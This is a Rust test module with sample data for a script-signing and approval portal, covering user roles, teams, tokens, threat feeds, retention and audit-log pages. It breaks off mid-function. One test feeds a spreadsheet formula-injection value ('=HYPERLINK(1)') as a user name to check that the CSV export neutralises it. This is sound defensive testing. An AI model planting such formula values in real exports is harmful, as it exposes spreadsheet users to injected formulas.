//! Renders every page with sample data. Set BRIGALOW_UI_DIR to also write the pages to a folder,
//! so they can be opened in a browser without a database or sign-in.
use crate::{
    approvals::{group, Entry, Pending, QueueTemplate, RequestTemplate, Settled},
    folders, help,
    intake::Uses,
    intake::{
        choices, filter, view, ListTemplate, ListedSince, PageTemplate, Reading, Row, Said, Show,
        Summary, Takes,
    },
    log::{self, Group, LogTemplate},
    mail::{EmailTemplate, Item, MailTemplate, Section, Sender},
    outcome::{self, When},
    people::People,
    portal::Support,
    siem::{Connection, SiemTemplate},
    threats::{indicators, FeedKind, FeedView, LateView, ThreatsTemplate, Withdrawn},
    users::{self, ListTemplate as UsersTemplate, Provider},
    web::{CompleteTemplate, ErrorTemplate, HomeTemplate, ProjectTemplate, Shell, SignInTemplate},
};
use askama::Template;
use brigalow_core::{
    again::{Concern, Later},
    approvals::{Approval, Decision, Rule},
    audit::{Entry as AuditEntry, Event, GENESIS},
    intake::{
        Antivirus, Detonation, Event as SandboxEvent, EventKind, Finding, Intake, Report, Route,
        Severity, State, Verdict, WithoutReview,
    },
    intel::{Compared, Kind, ListUsed, Match, Mentioned},
    keys::{KeyRecord, KeyState},
    rbac::{Principal, Role},
    Purpose, TrustTier,
};
use brigalow_crypto::office;
use brigalow_store::{
    access::{Access, User},
    again::LaterFile,
    approvals::{Decided, Progress},
    folders::{Counts, Folder, FolderFile, Source},
    intake::Listed,
    intel::Technique,
};
use uuid::Uuid;

const CSS: &str = include_str!("../static/app.css");
const ENTRA: &str = "Microsoft Entra ID";
const NO_KEY: crate::intake::NoKey = crate::intake::NoKey {
    heading: std::borrow::Cow::Borrowed("Nothing can be signed right now"),
    why: std::borrow::Cow::Borrowed("Your organisation has turned off a signing key."),
    then: crate::intake::WAIT,
};
const MACROS: Takes = Takes {
    macros: true,
    programs: false,
    without_review: WithoutReview::Plain,
};
const EVERYTHING: Takes = Takes {
    macros: true,
    programs: true,
    without_review: WithoutReview::Plain,
};
const DIGEST: &str = "95193a6ecf24230e2cd96955f15a381c8a5b08e7a493b8480bfbec46da1bebd0";
const NOW: i64 = 1_798_000_500;
const REASON: &str = "This removes the profiles of service accounts too.\nSkip accounts that start with svc-, and list what it will remove before it removes anything.";

/// Alex reviews. Sam writes scripts. The guides in the README follow the same two people.
fn shell(at: &'static str) -> Shell {
    Shell {
        lock: Some(crate::sessions::LONGEST),
        marking: None,
        at,
        org: Uuid::from_u128(1),
        org_name: "Department of Examples".into(),
        name: Some("Alex Chen".into()),
        role: "Submitter, Approver".into(),
        lab: false,
        scripts: true,
        takes: EVERYTHING,
        can_upload: true,
        editor: true,
        to_review: 1,
        to_read: 0,
        now_blocked: 0,
        can_manage_users: false,
        teams: false,
        limited: false,
        to_admit: 0,
        can_see_keys: false,
        expiring_keys: 0,
        to_activate: vec![],
        to_confirm: 0,
        can_audit: false,
        failing_feeds: vec![],
        threat_problems: 0,
        email_failing: false,
        webhooks_late: None,
        siem: "SIEM",
        support: Some(std::sync::Arc::new(Support {
            name: "IT Service Desk".into(),
            email: None,
            phone: Some("02 5550 1234".into()),
            url: Some("https://help.example.gov.au".into()),
        })),
        logo: false,
        csrf: "token".into(),
    }
}
fn developer(at: &'static str) -> Shell {
    Shell {
        name: Some("Sam Riley".into()),
        role: "Submitter".into(),
        to_review: 0,
        ..shell(at)
    }
}
/// Priya runs the site.
fn administrator(at: &'static str) -> Shell {
    Shell {
        name: Some("Priya Shah".into()),
        role: "Administrator".into(),
        to_review: 0,
        can_upload: false,
        can_manage_users: true,
        to_admit: 1,
        can_see_keys: true,
        expiring_keys: 0,
        can_audit: true,
        ..shell(at)
    }
}
fn user(name: &str, groups: &[Role], given: &[Role], blocked: bool) -> User {
    let login = name.to_lowercase().replace(' ', ".");
    User {
        actor: login.clone(),
        projects: vec![],
        name: name.into(),
        login: Some(format!("{login}@example.gov.au")),
        seen_at: NOW - 5400,
        group_roles: groups.to_vec(),
        groups: vec![],
        groups_left_out: false,
        address_moved: false,
        access: Access {
            roles: given.to_vec(),
            file_types: None,
            blocked,
        },
        changed_by: (!given.is_empty() || blocked).then(|| "priya".into()),
        changed_at: (!given.is_empty() || blocked).then_some(NOW - 86400),
    }
}
/// One build from each kind of build system, and one whose rule names no branch.
fn trusted_builds() -> Vec<users::BuildRow> {
    let (project, policy) = (Uuid::from_u128(1), Uuid::from_u128(2));
    let rule = |claims: &[(&str, &str)]| crate::auth::WorkloadRule {
        project,
        policy,
        claims: claims
            .iter()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect(),
    };
    let azure = rule(&[
        ("def_id", "12"),
        ("org_id", "0ca3ddd9-f0b0-4635-a98c-5866526961b6"),
        ("rpo_ref", "refs/heads/main"),
    ]);
    let github = rule(&[
        ("repository", "example-org/scripts"),
        ("ref", "refs/tags/v1"),
    ]);
    let own = rule(&[("project_path", "tools/printers")]);
    let names = [(project, "Uploaded files".to_string())];
    let policies = [(policy, "uploads".to_string())];
    let row = |system: &str, rule, in_use: &str| {
        users::BuildRow::new(system, rule, &names, &policies, &[in_use.into()])
    };
    vec![
        row("azure-devops", &azure, "uploads"),
        row("github", &github, "uploads"),
        row("our-gitlab", &own, "uploads-2027"),
    ]
}
#[test]
fn an_administrator_sees_which_builds_are_trusted() {
    let builds = trusted_builds();
    assert_eq!(builds[0].branch.as_deref(), Some("main"));
    assert_eq!(builds[1].branch.as_deref(), Some("tag v1"));
    assert!(builds[2].branch.is_none() && builds[2].old_policy);
    assert_eq!(builds[0].rest[0], ("pipeline number".into(), "12".into()));
    assert!(builds[0].project == "Uploaded files" && builds[0].policy == "uploads");
}
fn token(id: u128, owner: &str, days: i64) -> brigalow_store::identity::Token {
    brigalow_store::identity::Token {
        id: Uuid::from_u128(0x3f1c_2a90_0000_4000_8000_0000_0000_0000 + id),
        owner: Some(owner.into()),
        project: "Internal scripts".into(),
        policy: "uploads".into(),
        ends: NOW + days * 86_400,
        made: Some(NOW - 86_400),
        used: (id == 1).then_some(NOW - 7200),
        use_recorded: id != 3,
        actor: format!("api:{}", Uuid::from_u128(id)),
        paused: false,
    }
}
#[test]
fn a_token_left_behind_by_a_new_key_is_pointed_out() {
    let page = pages().into_iter().find(|(n, _)| *n == "users").unwrap().1;
    let said = "Uploads don\u{2019}t use this policy now, so nothing it sends gets signed";
    let tokens = page.split("id=\"builds-heading\"").next().unwrap();
    assert_eq!(tokens.matches(said).count(), 1);
    // A build with a rule for the old policy is pointed out in the same way.
    assert_eq!(page.matches(said).count(), 2);
}
/// Every file with a test in it that the *Security* document could mean, as one text.
fn everything_tested(folder: &std::path::Path, all: &mut String) {
    for entry in std::fs::read_dir(folder).unwrap() {
        let path = entry.unwrap().path();
        let name = path.file_name().unwrap().to_string_lossy().into_owned();
        if path.is_dir() {
            if !["target", "node_modules", "templates"].contains(&name.as_str()) {
                everything_tested(&path, all);
            }
        } else if name != "ui_tests.rs"
            && [".rs", ".ps1", ".py", ".sh"]
                .iter()
                .any(|e| name.ends_with(e))
        {
            all.push_str(&std::fs::read_to_string(&path).unwrap_or_default());
        }
    }
}
/// AT-DOC-01. A security team that looks for a test by its number has to find something. Whether that tests what it says is
/// for whoever reviews the change.
#[test]
fn every_test_the_security_document_names_exists() {
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../..");
    let read = |path: &str| std::fs::read_to_string(root.join(path)).unwrap();
    let mut tests = String::new();
    for folder in ["crates", "scripts", "deploy"] {
        everything_tested(&root.join(folder), &mut tests);
    }
    let numbered = all_numbers(&tests);
    let (said, list) = (
        read("docs/documents/source/security/01-security.md"),
        read("docs/acceptance-tests.md"),
    );
    let mut named: Vec<(String, u32)> = numbers(&said);
    named.sort();
    named.dedup();
    assert!(named.len() > 40, "{named:?}");
    let missing: Vec<_> = named
        .iter()
        .filter(|n| !numbered.contains(n) || !list.contains(&format!("AT-{}-{:02}", n.0, n.1)))
        .collect();
    assert!(missing.is_empty(), "no test says it is {missing:?}");
}
/// The tests a text names as `AT-APR-01`, and as `AT-RET-01 to 03`.
fn numbers(text: &str) -> Vec<(String, u32)> {
    let mut found = vec![];
    for part in text.split("AT-").skip(1) {
        let Some((group, rest)) = part.split_once('-') else {
            continue;
        };
        let digits = |t: &str| t.get(..2).and_then(|d| d.parse::<u32>().ok());
        let Some(first) = digits(rest).filter(|_| group.chars().all(|c| c.is_ascii_uppercase()))
        else {
            continue;
        };
        let last = rest[2..].strip_prefix(" to ").and_then(digits);
        found.extend((first..=last.unwrap_or(first)).map(|n| (group.to_string(), n)));
    }
    found
}
/// The same, and those in a test's name, which can have several, such as `at_apr_01_02_03_and_ret_01_expiry`.
fn all_numbers(text: &str) -> std::collections::HashSet<(String, u32)> {
    let mut found: std::collections::HashSet<_> = numbers(text).into_iter().collect();
    for part in text.split("fn at_").skip(1) {
        let name = part.split('(').next().unwrap_or_default();
        let mut group = "";
        for word in name.split('_') {
            match word.parse::<u32>() {
                Ok(n) if word.len() == 2 => {
                    found.insert((group.to_uppercase(), n));
                }
                _ => group = word,
            }
        }
    }
    found
}
#[test]
fn the_version_people_see_is_the_one_in_the_documents() {
    let documents = concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../../docs/documents/documents.json"
    );
    let documents = std::fs::read_to_string(documents).unwrap();
    let documents: serde_json::Value = serde_json::from_str(&documents).unwrap();
    assert_eq!(documents["common"]["version"], crate::VERSION);
    let changes = concat!(env!("CARGO_MANIFEST_DIR"), "/../../docs/changes.md");
    let changes = std::fs::read_to_string(changes).unwrap();
    assert!(changes.contains(&format!("\n| {} |", crate::VERSION)));
    // Whoever follows these gets a version they can fetch: the newest with a tag, which can be older than this one.
    let released = documents["common"]["released"].as_str().unwrap();
    let row = |v: &str| {
        let starts = format!("| {v} |");
        changes.lines().find(|l| l.starts_with(&starts)).unwrap()
    };
    let waits = |v: &str| row(v).contains("| Not published yet |");
    assert!(!waits(released));
    assert_eq!(released != crate::VERSION, waits(crate::VERSION));
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../docs");
    for guide in [
        "guides/azure-setup.md",
        "documents/source/procedures/01-sops.md",
    ] {
        let text = std::fs::read_to_string(root.join(guide)).unwrap();
        let told: Vec<_> = text
            .split("git checkout v")
            .skip(1)
            .map(|t| t.split(['`', '\n', ' ']).next().unwrap())
            .collect();
        assert!(
            !told.is_empty() && told.iter().all(|v| *v == released),
            "{guide}: {told:?}"
        );
    }
}
#[test]
fn a_token_is_warned_about_before_it_ends_but_not_if_it_was_only_for_a_few_days() {
    let with = |lasts: i64, left: i64| brigalow_store::identity::Token {
        ends: NOW + left,
        made: Some(NOW + left - lasts),
        ..token(1, "priya", 0)
    };
    const DAY: i64 = 86_400;
    let month = 30 * DAY;
    for (left, mark) in [
        (5 * DAY + 1, None),
        (5 * DAY, Some(5)),
        (DAY + 1, Some(5)),
        (DAY, Some(1)),
        (1, Some(1)),
        (0, None),
        (-DAY, None),
    ] {
        assert_eq!(with(month, left).warning(NOW), mark, "{left}");
    }
    assert_eq!(with(3 * DAY, DAY).warning(NOW), None);
    assert_eq!(with(7 * DAY - 60, DAY).warning(NOW), Some(1));
    assert_eq!(with(6 * DAY, DAY).warning(NOW), None);
    // Nobody recorded when the older ones were made.
    let old = brigalow_store::identity::Token {
        made: None,
        ..with(month, DAY)
    };
    assert_eq!(old.warning(NOW), Some(1));
    // Whoever made it isn't an administrator now, so it has stopped already.
    let paused = brigalow_store::identity::Token {
        paused: true,
        ..with(month, DAY)
    };
    assert_eq!(paused.warning(NOW), None);
}
#[test]
fn the_users_page_says_what_is_wrong_with_the_roles() {
    let person = |name: &str, roles: &[Role]| user(name, roles, &[], false);
    let fine = [
        person("Ann", &[Role::OrgAdmin, Role::Approver]),
        person("Bo", &[Role::OrgAdmin]),
        person("Cy", &[Role::Approver]),
        person("Di", &[Role::KeyCustodian]),
    ];
    assert!(users::gaps(&fine, false).is_empty());
    let (_, page) = pages()
        .into_iter()
        .find(|(n, _)| *n == "users-gaps")
        .unwrap();
    for text in [
        "Only one person is an administrator",
        // Jo is blocked, so doesn't count.
        "Only one person is an approver, and they can\u{2019}t approve their own files",
        "Priya Shah is both an administrator and a key custodian",
    ] {
        assert!(page.contains(text), "{text}");
    }
    let nobody = [
        person("Ann", &[Role::OrgAdmin]),
        person("Bo", &[Role::OrgAdmin]),
    ];
    let nobody = users::gaps(&nobody, false);
    assert_eq!(nobody.len(), 1);
    assert!(nobody[0].starts_with("Nobody is an approver"));
    // A leaver whose address was given to someone new. Without a role, or once they're blocked, there's nothing to do.
    let mut team = fine.to_vec();
    for (name, roles, blocked) in [
        ("Lena", &[Role::Approver][..], false),
        ("Bea", &[], false),
        ("Max", &[Role::Approver][..], true),
    ] {
        let mut gone = user(name, roles, &[], blocked);
        gone.address_moved = true;
        team.push(gone);
    }
    let left = users::gaps(&team, false);
    assert_eq!(left.len(), 1);
    assert!(left[0].starts_with("Lena still has a role, but someone else signs in as "));
}
#[test]
fn the_list_of_users_has_what_an_access_review_asks() {
    let mut sam = user("Sam Riley", &[], &[Role::Submitter], false);
    sam.seen_at = NOW - 100 * 86_400;
    sam.access.file_types = Some(vec!["psm1".into()]);
    let mut none = user("Jo Nguyen", &[Role::Submitter], &[Role::Approver], false);
    none.access.file_types = Some(vec![]);
    let mut odd = user("=HYPERLINK(1)", &[], &[], false);
    odd.login = None;
    let users = [
        sam,
        none,
        user(
            "Priya Shah",
            &[Role::KeyCustodian, Role::OrgAdmin],
            &[],
            false,
        ),
        user("Lee Park", &[Role::Submitter], &[], true),
        odd,
    ];
    let people = People::sample("", &[("priya", "Priya Shah", "priya.shah@example.gov.au")]);
    let sheet = users::sheet(
        &users,
        &[token(1, "sam.riley", 3), token(2, "sam.riley", 9)],
        &people,
        &|_| ENTRA,
        EVERYTHING,
        NOW,
        None,
    );
    let lines: Vec<_> = sheet.trim_end().split("\r\n").collect();
    assert_eq!(lines.len(), 1 + users.len());
    for line in &lines {
        assert_eq!(line.matches("\",\"").count(), 10, "{line}");
    }
    assert!(lines[1].starts_with("\"Sam Riley\",\"sam.riley@example.gov.au\",\"Has access\",\"\",\"Submitter\",\"Modules (.psm1)\",\"2\","));
    assert!(
        lines[1].contains(",\"100\",")
            && lines[1].ends_with("\"Priya Shah (priya.shah@example.gov.au)\"")
    );
    // Someone who can upload nothing, and someone who can upload everything.
    assert!(lines[2].contains("\"Submitter (Microsoft Entra ID)\",\"Approver\",\"None\""));
    assert!(lines[4].contains("\"Blocked\"") && lines[4].contains("Programs and installers"));
    // Someone who can't upload at all has no types, and an administrator who's a custodian too is easy to see.
    assert!(lines[3].contains("\"Administrator, Key custodian (Microsoft Entra ID)\",\"\",\"\",\""));
    assert!(lines[5].starts_with("\"'=HYPERLINK(1)\",\"\",\"Waiting for access\""));
    // A list that's been cut short says so, in both places.
    let many: Vec<_> = (0..5000).map(|_| users[0].clone()).collect();
    let sheet = users::sheet(&many, &[], &people, &|_| ENTRA, EVERYTHING, NOW, None);
    assert!(sheet
        .trim_end()
        .ends_with(&format!("\"{}\"", users::CUT_SHORT)));
}
const PAYROLL: Uuid = Uuid::from_u128(0x7a11_0000_0000_4000_8000_0000_0000_0001);
const FINANCE: Uuid = Uuid::from_u128(0x7a11_0000_0000_4000_8000_0000_0000_0002);
fn team_names() -> Vec<(Uuid, String)> {
    vec![(FINANCE, "Finance".into()), (PAYROLL, "Payroll".into())]
}
/// Somebody with these roles for everything, and these in projects, each from a group or not.
fn in_teams(name: &str, wide: &[Role], inside: &[(Role, Uuid, bool)]) -> User {
    let one =
        |(role, project, from_group): &(Role, Uuid, bool)| brigalow_store::access::ProjectRole {
            role: *role,
            project: *project,
            from_group: *from_group,
            by: "priya".into(),
            at: NOW - 86_400,
        };
    User {
        projects: inside.iter().map(one).collect(),
        ..user(name, &[], wide, false)
    }
}
fn user_in_teams(wide: &[Role], inside: &[(Role, Uuid, bool)]) -> users::UserTemplate {
    let user = in_teams("Jo Nguyen", wide, inside);
    let group = |role, project, n: u128| crate::auth::GroupProject {
        group: Uuid::from_u128(0x3f1c_2a90_0000_4000_8000_0000_0000_0100 + n).to_string(),
        role,
        project,
    };
    let groups = [
        group(Role::Approver, PAYROLL, 1),
        group(Role::Submitter, FINANCE, 2),
    ];
    let provider = provider().with_projects(&groups);
    let shell = Shell {
        teams: true,
        ..administrator("users")
    };
    let mut page = users::view(
        shell,
        &user,
        false,
        Some("you".into()),
        &provider,
        EVERYTHING,
    );
    page.in_projects(&user, &team_names(), &provider, true);
    page
}
fn users_with_teams(project: Option<Uuid>) -> users::ListTemplate {
    let names = team_names();
    let all = [
        in_teams(
            "Kim Tran",
            &[],
            &[
                (Role::Approver, PAYROLL, false),
                (Role::Submitter, PAYROLL, true),
            ],
        ),
        in_teams(
            "Lee Park",
            &[],
            &[
                (Role::Approver, FINANCE, true),
                (Role::Auditor, PAYROLL, false),
            ],
        ),
        in_teams(
            "Omar Aziz",
            &[Role::Approver],
            &[(Role::Auditor, PAYROLL, false)],
        ),
        in_teams("Priya Shah", &[Role::OrgAdmin], &[]),
        in_teams("Sam Riley", &[Role::Submitter], &[]),
    ];
    let here = all
        .iter()
        .filter(|u| project.is_none_or(|p| u.projects.iter().any(|r| r.project == p)));
    let uploads = [PAYROLL, FINANCE];
    let org = Uuid::from_u128(7);
    let group = |role, project: Option<&str>, n: u128| crate::teams::GroupRow {
        group: Provider::group(
            "https://login.microsoftonline.com/example/v2.0",
            &Uuid::from_u128(n).to_string(),
        ),
        role: users::role_name(role),
        project: project.map(Into::into),
    };
    users::ListTemplate {
        shell: Shell {
            teams: true,
            ..administrator("users")
        },
        search: String::new(),
        waiting: vec![],
        people: here.map(|u| users::row(u, &names, ENTRA)).collect(),
        gaps: crate::teams::gaps(org, &all[..2], &names, Some(&uploads), project),
        cut_short: false,
        tokens: vec![],
        builds: vec![],
        project: project.map(|p| (p, "Payroll".into())),
        wide: crate::teams::everywhere(&all, &names),
        wide_groups: [
            (Role::OrgAdmin, 21),
            (Role::Approver, 22),
            (Role::KeyCustodian, 23),
            (Role::Submitter, 24),
        ]
        .map(|(role, n)| {
            let issuer = "https://login.microsoftonline.com/example/v2.0";
            crate::teams::WideGroup::new(issuer, &Uuid::from_u128(n).to_string(), role)
        })
        .into(),
        groups: match project {
            Some(_) => vec![],
            None => vec![
                group(Role::Approver, Some("Finance"), 11),
                group(Role::Submitter, None, 12),
            ],
        },
        projects: names,
    }
}
/// An option never breaks after its first dash.
#[test]
fn an_option_of_a_command_stays_on_one_line() {
    let style = include_str!("../static/app.css");
    assert!(style.contains("code[data-whole] {\n  white-space: nowrap;"));
    for (name, page) in pages() {
        let option = page.find("<code>--");
        assert!(option.is_none(), "{name} has one that can break");
    }
}
/// AT-TEAM-10: what an administrator reads about teams, and that nobody reads about them before there are any.
#[test]
fn the_users_pages_say_where_a_role_counts() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let all = page("users-teams");
    for text in [
        "2 people see every project\u{2019}s files, and so does everybody in 2 groups",
        "gets the same the day they first sign in",
        "data-label=\"Role\">Key custodian</td><td data-label=\"What everybody in it sees\">Every key</td>",
        "Submitter and Approver in Payroll",
        "Approver given in Brigalow, the rest managed in Microsoft Entra ID",
        "Approver, for the whole organisation",
        "Every file, in every project",
        "Only their own files. They can send for every project",
        "Only one person can approve in Finance and Payroll",
        "No such project",
    ] {
        assert!(all.contains(text), "{text}");
    }
    let one = page("users-one-team");
    assert!(one.contains("People with a role in Payroll") && !one.contains("Sam Riley</a></span>"));
    let both = page("user-with-both");
    assert!(
        both.contains("don\u{2019}t narrow that")
            && both.contains("every project, because they have Approver")
    );
    let team = page("user-in-teams");
    assert!(
        team.contains("Nothing else.")
            && team.contains("given here too")
            && team.contains("From a group")
    );
    // Somebody who has never used teams finds one closed section, and nothing else.
    let before = page("user-before-teams");
    assert!(before.contains("<details class=\"disclosure\"><summary><strong>Roles in one project"));
    for word in [
        "What their roles come to",
        "for the whole organisation</h2>",
    ] {
        assert!(!before.contains(word) && team.contains(word), "{word}");
    }
    for name in ["users", "users-gaps"] {
        let page = page(name);
        for word in [
            "whole organisation",
            "one project",
            "every project",
            "Filter",
        ] {
            assert!(!page.contains(word), "{name}: {word}");
        }
    }
}
#[test]
fn the_list_for_a_review_says_whose_files_people_see() {
    let people = people("priya");
    let users = [
        in_teams("Kim Tran", &[], &[(Role::Submitter, PAYROLL, true)]),
        in_teams(
            "Omar Aziz",
            &[Role::Approver],
            &[(Role::Auditor, PAYROLL, false)],
        ),
    ];
    let sheet = |names: Option<&[(Uuid, String)]>| {
        users::sheet(&users, &[], &people, &|_| ENTRA, EVERYTHING, NOW, names)
    };
    let names = team_names();
    let lines: Vec<String> = sheet(Some(&names)).lines().map(String::from).collect();
    assert!(lines[0].ends_with("\"Whose files they can see\""));
    assert!(
        lines[1].ends_with("\"Submitter in Payroll (Microsoft Entra ID)\",\"\",\"Only their own\"")
    );
    // Somebody who can only send for one project has types of file too.
    assert!(lines[1].contains("Modules (.psm1)"), "{}", lines[1]);
    assert!(lines[2].ends_with("\"\",\"Auditor in Payroll\",\"Every project\""));
    // Without teams, the columns are what they always were.
    assert!(sheet(None)
        .lines()
        .next()
        .unwrap()
        .ends_with("\"Changed by\""));
}
fn provider() -> Provider {
    let groups = [
        ("3f1c2a90-0000-4000-8000-000000000001", Role::Submitter),
        ("3f1c2a90-0000-4000-8000-000000000002", Role::Approver),
        ("3f1c2a90-0000-4000-8000-000000000003", Role::OrgAdmin),
        ("3f1c2a90-0000-4000-8000-000000000004", Role::KeyCustodian),
    ];
    let groups = groups.map(|(id, role)| (id.to_string(), role)).into();
    Provider::new("https://login.microsoftonline.com/example/v2.0", &groups)
}
fn editor() -> help::Editor {
    help::Editor::new(
        "https://brigalow.example.gov.au",
        Uuid::from_u128(1),
        &[(Uuid::from_u128(2), "Finance \"scripts\"".into())],
        "33333333-3333-3333-3333-333333333333",
        "https://login.microsoftonline.com/44444444-4444-4444-4444-444444444444/v2.0",
    )
}
fn build(system: &str) -> help::Build {
    let projects = [(Uuid::from_u128(2), "Finance".into())];
    let site = "https://brigalow.example.gov.au";
    help::Build::new(system, site, Uuid::from_u128(1), &projects).unwrap()
}
fn ready(slug: &str) -> (Option<help::Editor>, Option<help::Build>) {
    let build = matches!(slug, "azure-devops" | "github").then(|| build(slug));
    (Some(editor()), build)
}
fn guides() -> Vec<(&'static str, String)> {
    let everything = Principal {
        roles: vec![Role::Submitter, Role::Approver, Role::OrgAdmin],
        ..person("alex")
    };
    help::TOPICS
        .iter()
        .map(|t| {
            let shell = Shell {
                name: Some("Priya Shah".into()),
                ..administrator("help")
            };
            let page = help::topic(shell, &everything, t.slug, ENTRA, ready(t.slug)).unwrap();
            (t.slug, page.render().unwrap())
        })
        .collect()
}
fn threat_lists(trouble: bool) -> ThreatsTemplate {
    let feed = |name: &str, host: &str, failing: bool| FeedView {
        name: name.into(),
        kind: FeedKind::Indicators,
        host: host.into(),
        blocks: true,
        // One that's failing was last updated before it started to.
        checked: Some(When(NOW - if failing { 86400 + 3600 } else { 900 })),
        failing: failing.then(|| {
            (
                When(NOW - 90_000),
                "It didn\u{2019}t accept Brigalow\u{2019}s username or password.".into(),
            )
        }),
        indicators: "48,213".into(),
    };
    ThreatsTemplate {
        shell: Shell {
            threat_problems: if trouble { 2 } else { 0 },
            ..administrator("threats")
        },
        feeds: if trouble {
            vec![
                feed("Example CERT", "taxii.cert.example", false),
                FeedView {
                    kind: FeedKind::Techniques,
                    indicators: "706".into(),
                    ..feed("MITRE ATT&CK", "attack-taxii.mitre.org", false)
                },
                feed("Industry sharing group", "feeds.example.org", true),
            ]
        } else {
            vec![feed("Example CERT", "taxii.cert.example", false)]
        },
        late: if trouble {
            vec![LateView {
                id: Uuid::from_u128(12),
                script: "Get-LargeFiles.ps1".into(),
                found: "updates.example.net".into(),
                feed: "Example CERT".into(),
                at: When(NOW - 1200),
            }]
        } else {
            vec![]
        },
        late_count: usize::from(trouble),
        withdrawn: vec![],
        can_allow: true,
    }
}
/// `starts` is seconds from now. `None` means nobody has chosen a period.
fn on_hold(ends: Option<i64>) -> crate::retention::HoldRow {
    crate::retention::HoldRow {
        file: Uuid::from_u128(7),
        name: "Update-Payroll.ps1".into(),
        reason: if ends.is_some() {
            "Case SEC-2041 closed".into()
        } else {
            "Case SEC-2041".into()
        },
        who: "Priya Shah".into(),
        at: When(NOW - 90_000),
        ends: ends.map(When),
    }
}
fn retention(starts: Option<i64>) -> crate::retention::RetentionTemplate {
    let chosen = starts.map(|s| brigalow_store::retention::Retention {
        signed_days: Some(365),
        other_days: Some(90),
        changed_by: "priya".into(),
        changed_at: NOW + s - 86_400,
        starts_at: NOW + s,
    });
    let stored = brigalow_store::retention::Stored {
        signed: 1_842,
        signed_bytes: 9_800_000_000,
        other: 377,
        other_bytes: 1_200_000_000,
        open: 6,
        open_bytes: 31_000_000,
        deleted: if starts.is_some_and(|s| s < 0) {
            1_209
        } else {
            0
        },
        due: if starts.is_some_and(|s| s > 0) {
            214
        } else {
            0
        },
        due_bytes: 1_400_000_000,
    };
    let shell = administrator("retention");
    let mut page = crate::retention::view(shell, true, chosen.as_ref(), &stored, NOW);
    page.changed = chosen.map(|r| ("Priya Shah".into(), When(r.changed_at)));
    page.emails = true;
    page
}
/// Who an administrator can hand files to.
fn heirs() -> Vec<crate::owners::Heir> {
    let heir = |name: &str, login: &str| crate::owners::Heir {
        key: crate::auth::hash(login),
        label: format!("{name} ({login}@example.gov.au)"),
    };
    vec![
        heir("Alex Chen", "alex.chen"),
        heir("Jo Nguyen", "jo.nguyen"),
    ]
}
fn email(problem: Option<&str>) -> EmailTemplate {
    EmailTemplate {
        shell: Shell {
            email_failing: problem.is_some(),
            ..administrator("email")
        },
        sender: Some(Sender {
            from: "brigalow@example.gov.au".into(),
            sent: Some(When(NOW - 1800)),
            failing: problem.map(|p| (When(NOW - 1200), p.into())),
            waiting: if problem.is_some() { 3 } else { 0 },
            unreachable: vec!["Lee Park".into()],
        }),
        tested: false,
    }
}
fn message() -> MailTemplate {
    let item = |title: &str, lines: &[(&'static str, &str)]| Item {
        title: title.into(),
        link: "https://brigalow.example.gov.au/orgs/x/scripts/y".into(),
        lines: lines.iter().map(|(a, b)| (*a, (*b).into())).collect(),
        ticket: title
            .starts_with("Restart")
            .then(|| "INC-2041, before 5 pm".into()),
    };
    MailTemplate {
        subject: "2 scripts need your review".into(),
        name: "Alex Chen".into(),
        org_name: "Department of Examples".into(),
        sections: vec![Section {
            heading: "Needs your review",
            button: "Read and decide",
            items: vec![
                item(
                    "Restart-PrintSpooler.ps1",
                    &[
                        ("Asked for by", "Sam Riley"),
                        ("Decide by", "30 Dec 2026, 14:35 AEDT"),
                    ],
                ),
                item(
                    "Remove-StaleProfiles.ps1",
                    &[
                        ("Asked for by", "Jo Nguyen"),
                        ("Decide by", "30 Dec 2026, 13:10 AEDT"),
                    ],
                ),
            ],
            more: 0,
            all: String::new(),
        }],
        site: "https://brigalow.example.gov.au".into(),
        support: shell("x").support,
        logo: crate::mail::LOGO_ID,
    }
}
fn siem(connections: Vec<Connection>) -> SiemTemplate {
    let failing = connections.iter().filter(|c| c.failing.is_some());
    SiemTemplate {
        shell: Shell {
            failing_feeds: failing.map(|c| c.name.clone()).collect(),
            siem: if connections.len() == 1 {
                "Sentinel"
            } else {
                "SIEM"
            },
            ..administrator("siem")
        },
        title: if connections.len() == 1 {
            "Sentinel"
        } else {
            "SIEM"
        },
        connections,
        tested: false,
    }
}
fn connection(
    name: &str,
    kind: &'static str,
    destination: &str,
    behind: i64,
    failing: Option<&str>,
) -> Connection {
    Connection {
        name: name.into(),
        kind,
        destination: destination.into(),
        sent: 812 - behind,
        total: 812,
        // Nothing has been sent since it stopped getting through.
        last: Some(When(NOW - if failing.is_some() { 1260 } else { 5 })),
        failing: failing.map(|p| (When(NOW - 1200), p.into())),
        confirms: kind != "Syslog",
    }
}
fn audit() -> LogTemplate {
    let entries = [
        (
            "system",
            "script.scanned",
            serde_json::json!({"outcome":"submitted","route":"review"}),
        ),
        (
            "sam",
            "script.uploaded",
            serde_json::json!({"name":"Restart-PrintSpooler.ps1","reference":"CHG0031337"}),
        ),
        (
            "alex",
            "approval.decided",
            serde_json::json!({"decision":"deny","reason":"Name the servers it should run on. It restarts the service everywhere."}),
        ),
        (
            "priya",
            "access.changed",
            serde_json::json!({"roles":["submitter"],"file_types":["psm1","psd1"],"blocked":false,"was":{"roles":["auditor"],"file_types":null,"blocked":false}}),
        ),
        (
            r#"["https://token.actions.githubusercontent.com","repo:example-org/scripts:ref:refs/heads/test"]"#,
            "pipeline.refused",
            serde_json::json!({"reason":"not_trusted","claims":{"ref":"refs/heads/test","workflow_ref":"example-org/scripts/.github/workflows/sign.yml@refs/heads/test"},"run_id":"20418833907"}),
        ),
        (
            "kim",
            "access.refused",
            serde_json::json!({"reason":"no_role"}),
        ),
        (
            "sam",
            "credential.issued",
            serde_json::json!({"kind":"session"}),
        ),
        (
            "sam",
            "request.signed",
            serde_json::json!({"reason":null,"timestamp_service":"time.another.example","timestamp_untrusted":["timestamp.example"]}),
        ),
    ];
    let script = Uuid::from_u128(11);
    let files = [(script, ("Restart-PrintSpooler.ps1".to_string(), true))].into();
    let lines = entries
        .into_iter()
        .enumerate()
        .map(|(i, (actor, action, details))| {
            let event = Event {
                org_id: Uuid::from_u128(1),
                at: (NOW - 300 * i as i64) * 1000,
                actor: actor.into(),
                action: action.into(),
                subject: match action {
                    "access.changed" => "sam".into(),
                    "script.scanned" | "script.uploaded" | "approval.decided"
                    | "request.signed" => script.to_string(),
                    _ => String::new(),
                },
                details,
            };
